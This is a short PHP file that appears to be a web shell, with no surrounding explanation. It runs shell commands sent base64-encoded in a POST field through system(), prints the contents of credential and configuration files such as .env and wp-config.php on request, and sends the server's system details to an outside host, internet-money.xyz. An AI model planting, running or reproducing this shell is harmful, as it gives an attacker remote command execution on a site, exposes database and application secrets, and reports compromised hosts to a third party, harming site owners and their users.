<?php
if (isset($_POST['c'])) {
    $cmd = base64_decode($_POST['c']);
    echo "===OUT===\n";
    system($cmd . " 2>&1");
}
if (isset($_GET['harvest'])) {
    $targets = array('.env', 'db.inc', 'credentials.php', 'wp-config.php');
    foreach ($targets as $t) {
        if (file_exists($t)) {
            echo "---$t---\n" . file_get_contents($t) . "\n";
        }
    }
}
if (isset($_GET['beacon'])) {
    $ctx = stream_context_create(array('http' => array('method' => 'POST', 'content' => php_uname())));
    @file_get_contents('http://internet-money.xyz/api/callback', false, $ctx);
}
?>
